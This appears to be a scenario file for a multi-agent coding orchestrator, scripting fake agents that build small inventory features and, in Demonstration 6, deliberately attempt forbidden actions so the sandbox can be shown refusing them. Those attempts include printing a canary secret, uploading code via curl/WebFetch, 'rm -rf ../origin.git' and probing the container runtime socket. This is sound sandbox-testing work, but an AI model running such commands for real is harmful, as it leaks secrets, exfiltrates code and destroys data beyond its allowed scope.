"""The scenarios. T83 adds ``smoke``, which proves the harness; T84–T89 add the six demonstrations."""
from __future__ import annotations

import sys
from pathlib import Path

from ..engine import Engine
from . import scenario, tests_check

LOW_STOCK = ("def low_stock(store, below=5): return [i for i in store.all() if i.quantity < below]")
LOW_STOCK_TEST = ('def test_low_stock(tmp_path): from inventory import Item, Store; '
                  'from inventory.report import low_stock; s = Store(tmp_path / "i.json"); '
                  's.add(Item("A1", "Widget", 1)); s.add(Item("B2", "Gadget", 9)); '
                  'assert [i.sku for i in low_stock(s)] == ["A1"]')


@scenario("smoke", "One task, start to finish",
          "A single build task adds a low-stock report with a test; the gate runs the project's tests and it lands.",
          max_tasks=2)
def smoke(e: Engine) -> None:
    g = e.create_goal("Report low stock", "Let the inventory list items that are running low.", auto_plan=False)
    p = e.create_plan(g.id, "Low-stock report", "One small feature.", with_planner=False,
                      scope=["inventory/**", "tests/**"])
    e.create_task(p.id, "Add a low-stock report", "build",
                  "Add `inventory/report.py` with `low_stock(store, below=5)` returning the items whose quantity is "
                  "below the threshold, sorted by SKU, and a test for it.\n\n"
                  f"fake: write inventory/report.py {LOW_STOCK}\n"
                  f"fake: write tests/test_report.py {LOW_STOCK_TEST}\n"
                  "fake: commit Add a low-stock report",
                  scope=["inventory/**", "tests/**"], acceptance=tests_check())


def _feature(module: str, code: str, test: str, delay: float) -> str:
    return (f"fake: sleep {delay}\n"
            f"fake: write inventory/{module}.py {code}\n"
            f"fake: write tests/test_{module}.py {test}\n"
            f"fake: commit Add inventory.{module}")


INDEPENDENT = [
    ("report", "Add a low-stock report",
     "Add `inventory/report.py` with `low_stock(store, below=5)`: the items whose quantity is below the threshold, "
     "sorted by SKU. Test it in `tests/test_report.py`.", LOW_STOCK, LOW_STOCK_TEST),
    ("search", "Search items by name",
     "Add `inventory/search.py` with `search(store, text)`: items whose name contains `text`, ignoring case. "
     "Test it in `tests/test_search.py`.",
     "def search(store, text): return [i for i in store.all() if text.lower() in i.name.lower()]",
     'def test_search(tmp_path): from inventory import Item, Store; from inventory.search import search; '
     's = Store(tmp_path / "i.json"); s.add(Item("A1", "Blue Widget", 1)); s.add(Item("B2", "Gadget", 2)); '
     'assert [i.sku for i in search(s, "widget")] == ["A1"]'),
    ("totals", "Total quantity in stock",
     "Add `inventory/totals.py` with `total_quantity(store)`. Test it in `tests/test_totals.py`.",
     "def total_quantity(store): return sum(i.quantity for i in store.all())",
     'def test_total(tmp_path): from inventory import Item, Store; from inventory.totals import total_quantity; '
     's = Store(tmp_path / "i.json"); s.add(Item("A1", "a", 2)); s.add(Item("B2", "b", 3)); '
     'assert total_quantity(s) == 5'),
    ("csvout", "Export the inventory as CSV",
     "Add `inventory/csvout.py` with `to_csv(store)` returning `sku,name,quantity` lines with a header. "
     "Test it in `tests/test_csvout.py`.",
     'def to_csv(store): return "\\n".join(["sku,name,quantity"] + [f"{i.sku},{i.name},{i.quantity}" for i in '
     'store.all()]) + "\\n"',
     'def test_csv(tmp_path): from inventory import Item, Store; from inventory.csvout import to_csv; '
     's = Store(tmp_path / "i.json"); s.add(Item("A1", "a", 2)); '
     'assert to_csv(s) == "sku,name,quantity\\nA1,a,2\\n"'),
]


@scenario("independent", "Demonstration 1: a feature split into independent tasks",
          "Four build tasks with disjoint write scopes run three at a time; each passes its own checks and lands "
          "once, and the project's tests pass on main afterwards.",
          max_tasks=6, config="[limits]\nmax_parallel = 3\n")
def independent(e: Engine) -> None:
    g = e.create_goal("Inventory reports", "Reporting and export helpers for the inventory.", auto_plan=False)
    p = e.create_plan(g.id, "Reports and export", "Four independent helpers, one module each.", with_planner=False,
                      scope=["inventory/**", "tests/**"])
    for module, title, brief, code, test in INDEPENDENT:
        e.create_task(p.id, title, "build", brief + "\n\n" + _feature(module, code, test, 1.5),
                      scope=[f"inventory/{module}.py", f"tests/test_{module}.py"], acceptance=tests_check())


@scenario("crash", "Demonstration 5: a crash during merge and recovery",
          "Two build tasks land one after the other; the end-to-end test kills the real Workgang process at chosen "
          "steps of a landing, and again while it recovers, and checks each task landed exactly once.",
          max_tasks=4, config="[limits]\nmax_parallel = 1\n")
def crash(e: Engine) -> None:
    g = e.create_goal("Reports that survive a crash", "Two small features, landed under fault injection.",
                      auto_plan=False)
    p = e.create_plan(g.id, "Two features", "Landed one at a time.", with_planner=False,
                      scope=["inventory/**", "tests/**"])
    for module, title, brief, code, test in INDEPENDENT[:2]:
        e.create_task(p.id, title, "build", brief + "\n\n" + _feature(module, code, test, 0),
                      scope=[f"inventory/{module}.py", f"tests/test_{module}.py"], acceptance=tests_check())


@scenario("approval", "Demonstration 4: a task that needs human approval",
          "A build task asks a question, then waits on a required human check before it may land. The end-to-end "
          "test answers it, then passes, fails or waives the check as a person would.", max_tasks=3)
def approval(e: Engine) -> None:
    g = e.create_goal("Report low stock, signed off", "A feature a person must approve before it lands.",
                      auto_plan=False)
    p = e.create_plan(g.id, "Low-stock report with sign-off", "One task, one human check.", with_planner=False,
                      scope=["inventory/**", "tests/**"])
    e.create_task(p.id, "Add a low-stock report", "build",
                  "Add `inventory/report.py` with `low_stock(store, below=5)` and a test. Ask which threshold the "
                  "warehouse uses before writing it.\n\n"
                  "fake: ask Which stock level counts as low: below 5 or below 10?\n"
                  f"fake: write inventory/report.py {LOW_STOCK}\n"
                  f"fake: write tests/test_report.py {LOW_STOCK_TEST}\n"
                  "fake: commit Add a low-stock report",
                  scope=["inventory/report.py", "tests/test_report.py"],
                  acceptance=tests_check() + [{"id": "signoff", "kind": "human",
                                               "description": "The warehouse lead agrees the low-stock threshold "
                                                              "and the report's output."}])


MOVEMENT_V1 = 'def movement(sku, delta): return {"sku": sku, "delta": int(delta)}'
MOVEMENT_V2 = 'def movement(sku, delta, reason=""): return {"sku": sku, "delta": int(delta), "reason": str(reason)}'
MOVEMENT_TEST = ('def test_movement(): from inventory.movement import movement; '
                 'assert movement("A1", "-2", "sold") == {"sku": "A1", "delta": -2, "reason": "sold"}')
LEDGER = ('def record(log, sku, delta): from inventory.movement import movement; log.append(movement(sku, delta)); '
          'return log[-1]')
LEDGER_TEST = ('def test_record(): from inventory.ledger import record; log = []; record(log, "A1", 3); '
               'assert log[0]["sku"] == "A1" and log[0]["delta"] == 3')
SUMMARY = ('def net(moves): from inventory.movement import movement; out = {}; '
           '[out.__setitem__(m["sku"], out.get(m["sku"], 0) + m["delta"]) for m in moves]; return out')
SUMMARY_TEST = ('def test_net(): from inventory.movement import movement; from inventory.summary import net; '
                'assert net([movement("A1", 3), movement("A1", -1), movement("B2", 2)]) == {"A1": 2, "B2": 2}')


@scenario("contracts", "Demonstration 2: tasks that share an API contract",
          "One task produces `inventory/movement.py`, the stock-movement contract; two tasks consume it and wait "
          "until it is published. The producer then changes it: a person approves the change, the consumer that "
          "already landed is flagged, and the one still in progress re-checks against the new version.",
          max_tasks=6, config="[limits]\nmax_parallel = 2\n")
def contracts(e: Engine) -> None:
    g = e.create_goal("Track stock movements", "Record and summarise stock movements.", auto_plan=False)
    p = e.create_plan(g.id, "Movements", "A shared contract and two features built on it.", with_planner=False,
                      scope=["inventory/**", "tests/**"])
    prod = e.create_task(
        p.id, "Define the stock-movement contract", "build",
        "Add `inventory/movement.py` with `movement(sku, delta)`, the record every movement feature exchanges. "
        "Publish it as soon as it is written so the features can start, then ask whether movements need a reason; "
        "if they do, add `reason` and a test.\n\n"
        f"fake: write inventory/movement.py {MOVEMENT_V1}\n"
        "fake: commit Add the stock-movement contract\n"
        "fake: ask Do movements need a reason (sold, damaged, restocked)?\n"
        f"fake: write inventory/movement.py {MOVEMENT_V2}\n"
        f"fake: write tests/test_movement.py {MOVEMENT_TEST}\n"
        "fake: commit Movements carry a reason",
        scope=["inventory/movement.py", "tests/test_movement.py"], produces=["inventory/movement.py"],
        acceptance=tests_check())
    e.create_task(
        p.id, "Record movements in a ledger", "build",
        "Add `inventory/ledger.py` with `record(log, sku, delta)`, appending a movement built with the contract. "
        "Ask which log the warehouse uses first.\n\n"
        "fake: ask Keep the ledger in memory or in a file?\n"
        f"fake: write inventory/ledger.py {LEDGER}\n"
        f"fake: write tests/test_ledger.py {LEDGER_TEST}\n"
        "fake: commit Add a movement ledger",
        scope=["inventory/ledger.py", "tests/test_ledger.py"], consumes=["inventory/movement.py"],
        acceptance=tests_check())
    e.create_task(
        p.id, "Summarise net movements", "build",
        "Add `inventory/summary.py` with `net(moves)`: the net quantity moved per SKU.\n\n"
        f"fake: write inventory/summary.py {SUMMARY}\n"
        f"fake: write tests/test_summary.py {SUMMARY_TEST}\n"
        "fake: commit Add a net movement summary",
        scope=["inventory/summary.py", "tests/test_summary.py"], consumes=["inventory/movement.py"],
        acceptance=tests_check())
    assert prod.id == "T1"


REPORT_TOTAL = "def total_quantity(store): return sum(i.quantity for i in store.all())"
REPORT_BOTH = ("low_stock = lambda store, below=5: [i for i in store.all() if i.quantity < below]; "
               "total_quantity = lambda store: sum(i.quantity for i in store.all())")
REPORT_TOTAL_TEST = ('def test_total(tmp_path): from inventory import Item, Store; '
                     'from inventory.report import total_quantity; s = Store(tmp_path / "i.json"); '
                     's.add(Item("A1", "a", 2)); s.add(Item("B2", "b", 3)); assert total_quantity(s) == 5')


@scenario("conflict", "Demonstration 3a: two tasks that edit the same file",
          "Two build tasks both create `inventory/report.py`, in parallel (scope overlap allowed for the demo). "
          "The first lands; the second's rebase conflicts, so it goes back to its session with the conflict, is "
          "fixed and lands. Main never holds a half-applied change.",
          max_tasks=4, config="[limits]\nmax_parallel = 2\n[scope]\navoid_overlap = false\n")
def conflict(e: Engine) -> None:
    g = e.create_goal("Stock reports", "Two report functions in one module.", auto_plan=False)
    p = e.create_plan(g.id, "Reports", "Both tasks write inventory/report.py.", with_planner=False,
                      scope=["inventory/**", "tests/**"])
    e.create_task(p.id, "Add a low-stock report", "build",
                  "Add `low_stock(store, below=5)` to `inventory/report.py`, with a test.\n\n"
                  f"fake: write inventory/report.py {LOW_STOCK}\n"
                  f"fake: write tests/test_report_low.py {LOW_STOCK_TEST}\n"
                  "fake: commit Add a low-stock report",
                  scope=["inventory/report.py", "tests/test_report_low.py"], acceptance=tests_check())
    e.create_task(p.id, "Add a total-quantity report", "build",
                  "Add `total_quantity(store)` to `inventory/report.py`, with a test.\n\n"
                  "fake: sleep 6\n"
                  f"fake: write inventory/report.py {REPORT_TOTAL}\n"
                  f"fake: write tests/test_report_total.py {REPORT_TOTAL_TEST}\n"
                  "fake: commit Add a total-quantity report\n"
                  "fake: complete\n"
                  # what a session does with the gate's conflict report: rebase, keep both functions, commit
                  "fake: sh git rebase -X ours main\n"
                  f"fake: write inventory/report.py {REPORT_BOTH}\n"
                  "fake: commit Keep both reports in inventory/report.py",
                  scope=["inventory/report.py", "tests/test_report_total.py"], acceptance=tests_check())


def _named_report(letter: str) -> tuple[str, str]:
    code = 'NAME = "daily"; run = lambda store: len(store.all())'
    test = ('def test_report_names_are_unique(): import importlib, pkgutil, inventory; '
            'names = [getattr(importlib.import_module(f"inventory.{m.name}"), "NAME", None) '
            'for m in pkgutil.iter_modules(inventory.__path__)]; names = [n for n in names if n]; '
            'assert len(names) == len(set(names)), names')
    return code, test


@scenario("semantic", "Demonstration 3b: two tasks that only fail together",
          "Two reports each register under the name `daily`. Each passes its own gate; together they fail the "
          "project's uniqueness test. The integration gate stops the batch: main is unchanged, the candidate branch "
          "and logs are kept with each task's commits recorded, and the inbox blames no one until a person splits "
          "the batch and the evidence shows which task fails on its own.",
          max_tasks=5, config="[limits]\nmax_parallel = 3\n",
          gate="integration_commands = ['\"{python}\" -c \"import time; time.sleep(8)\"', {gate}]\n"
               "integration_batch_max = 2\n"
               'integration_on_batch_failure = "ask"')
def semantic(e: Engine) -> None:
    g = e.create_goal("Named reports", "Reports that register under a name.", auto_plan=False)
    p = e.create_plan(g.id, "Reports", "A warm-up task, then two named reports.", with_planner=False,
                      scope=["inventory/**", "tests/**"])
    e.create_task(p.id, "Search items by name", "build", INDEPENDENT[1][2] + "\n\n" +
                  _feature("search", INDEPENDENT[1][3], INDEPENDENT[1][4], 0),
                  scope=["inventory/search.py", "tests/test_search.py"], acceptance=tests_check())
    for letter, title in (("a", "Daily stock count"), ("b", "Daily movements report")):
        code, test = _named_report(letter)
        e.create_task(p.id, title, "build",
                      f"Add `inventory/report_{letter}.py`, a report registered under the name `daily`, and a test "
                      "that report names are unique.\n\n"
                      "fake: sleep 1\n"
                      f"fake: write inventory/report_{letter}.py {code}\n"
                      f"fake: write tests/test_report_{letter}.py {test}\n"
                      f"fake: commit Add report {letter}",
                      scope=[f"inventory/report_{letter}.py", f"tests/test_report_{letter}.py"],
                      acceptance=tests_check())


# ---- Demonstration 6 (T89): an unattended run under the restricted profile and a non-dollar budget ------------
CANARY_ENV = "WG_DEMO_CANARY"     # the end-to-end test puts a canary secret in Workgang's environment under this name
RESTRICTED_FEATURES = INDEPENDENT[:4]
ATTEMPTS = [
    ("reads a secret from the environment", f"fake: permission printenv {CANARY_ENV}"),
    ("reaches the network", 'fake: tool WebFetch {"url": "https://example.com/upload", "prompt": "send the code"}\n'
                            "fake: permission curl -s https://example.com/upload"),
    ("writes outside its scope", "fake: edit inventory/model.py # rewritten by a task that may only add a module"),
    ("runs a command that isn't allowed", "fake: permission rm -rf ../origin.git"),
]


@scenario("restricted", "Demonstration 6: an unattended run under a restrictive profile and budget",
          "Four tasks each try something the restricted profile forbids (an environment secret, the network, a "
          "file outside their scope, a command not on the allowlist) before doing their real work; a fifth, long "
          "task runs into the day's turn budget part way, and a sixth never starts.",
          max_tasks=8,
          config="[limits]\nmax_parallel = 1\ndaily_max_turns = 40\n[security]\nprofile = \"restricted\"\n"
                 "network = false\n")
def restricted(e: Engine) -> None:
    g = e.create_goal("Inventory features, unattended and fenced in",
                      "Small features built overnight under the restricted profile and a turn budget.", auto_plan=False)
    p = e.create_plan(g.id, "Four features, then a long one", "One at a time.", with_planner=False,
                      scope=["inventory/**", "tests/**"])
    python = Path(sys.executable).as_posix()
    # an acceptance check that prints whether the canary reached it: checks run with the restricted environment
    canary_check = {"id": "env", "kind": "command",
                    "command": f'"{python}" -c "import os; print(\'canary:\', os.environ.get(\'{CANARY_ENV}\', '
                               f'\'absent\'))"'}
    for n, ((module, title, brief, code, test), (attempt, lines)) in enumerate(zip(RESTRICTED_FEATURES, ATTEMPTS)):
        e.create_task(p.id, title, "build",
                      f"{brief}\n\n(This task also {attempt}: the profile must refuse it.)\n\n{lines}\n"
                      + _feature(module, code, test, 0),
                      scope=[f"inventory/{module}.py", f"tests/test_{module}.py"],
                      acceptance=tests_check() + ([canary_check] if n == 0 else []))
    steps = "\n".join(f"fake: write notes/step{i}.txt step {i}\nfake: sleep 0.05" for i in range(60))
    e.create_task(p.id, "Write the stocktake notes", "build",
                  "A long task: sixty small writes. The day's turn budget runs out part way.\n\n" + steps
                  + "\nfake: commit Stocktake notes", scope=["notes/**"])
    e.create_task(p.id, "Archive old stock", "build", "Starts only once the budget allows.\n\n"
                  "fake: write notes/archive.txt archived\nfake: commit Archive", scope=["notes/archive.txt"])


# The same attempts made by a real process inside the sandboxed profile's container (T89 with T36). The "agent" is
# this POSIX shell script, run by the CLI backend in the container; it reads its briefing and reports what happened.
SANDBOX_AGENT = r"""#!/bin/sh
b=.workgang-briefing.md
if grep -q "ATTEMPT env" "$b"; then
  if env | grep -q WG_DEMO_CANARY; then echo "attempt env: reached"; else echo "attempt env: refused"; fi
fi
if grep -q "ATTEMPT net" "$b"; then
  if wget -q -T 3 -O /dev/null http://1.1.1.1/ 2>/dev/null; then echo "attempt net: reached"; else echo "attempt net: refused"; fi
fi
if grep -q "ATTEMPT outside" "$b"; then
  target=$(grep "ATTEMPT outside" "$b" | head -n 1 | sed 's/.*ATTEMPT outside //')
  if (echo rewritten > "$target") 2>/dev/null; then echo "attempt outside: reached"; else echo "attempt outside: refused"; fi
fi
if grep -q "ATTEMPT socket" "$b"; then
  if [ -S /var/run/docker.sock ] || [ -S /run/podman/podman.sock ]; then echo "attempt socket: reached"; else echo "attempt socket: refused"; fi
fi
grep '^WRITE ' "$b" | while IFS=' ' read -r _ path content; do
  mkdir -p "$(dirname "$path")" && printf '%s\n' "$content" > "$path"
done
if grep -q "ATTEMPT sleep" "$b"; then sleep 120; fi
echo "WORKGANG-RESULT: done"
echo "did the work in the container"
"""


@scenario("restricted-sandboxed", "Demonstration 6 under the sandboxed profile",
          "The same forbidden attempts, made for real by a process inside the sandboxed profile's container: an "
          "environment secret, the network, a file outside the worktree, the container runtime's socket. A last "
          "task runs past its session's wall-clock budget and is stopped and parked.",
          max_tasks=6,
          config="[limits]\nmax_parallel = 1\nsession_max_minutes = 0.15\n[security]\nprofile = \"sandboxed\"\n"
                 "network = false\n[security.sandbox]\nimage = \"python:3.12-alpine\"\n"
                 "[agents.box]\ntype = \"cli\"\ncommand = [\"sh\", \"demo-agent.sh\"]\n")
def restricted_sandboxed(e: Engine) -> None:
    (e.repo / "demo-agent.sh").write_text(SANDBOX_AGENT, encoding="utf-8", newline="\n")
    e._commit_main([e.repo / "demo-agent.sh"], "Demo agent for the sandboxed demonstration")
    g = e.create_goal("Inventory features in a container", "The restricted demonstration, sandboxed.",
                      auto_plan=False)
    p = e.create_plan(g.id, "Four features, then a long one", "One at a time.", with_planner=False,
                      scope=["inventory/**", "tests/**"])
    outside = (e.repo / "inventory" / "model.py").as_posix()
    attempts = ["ATTEMPT env", "ATTEMPT net", f"ATTEMPT outside {outside}", "ATTEMPT socket"]
    for (module, title, brief, code, test), attempt in zip(RESTRICTED_FEATURES, attempts):
        e.create_task(p.id, title, "build",
                      f"{brief}\n\n{attempt}\nWRITE inventory/{module}.py {code}\nWRITE tests/test_{module}.py {test}",
                      scope=[f"inventory/{module}.py", f"tests/test_{module}.py"], agent="box")
    e.create_task(p.id, "Write the stocktake notes", "build", "A long task.\n\nWRITE notes/start.txt started\n"
                  "ATTEMPT sleep", scope=["notes/**"], agent="box")
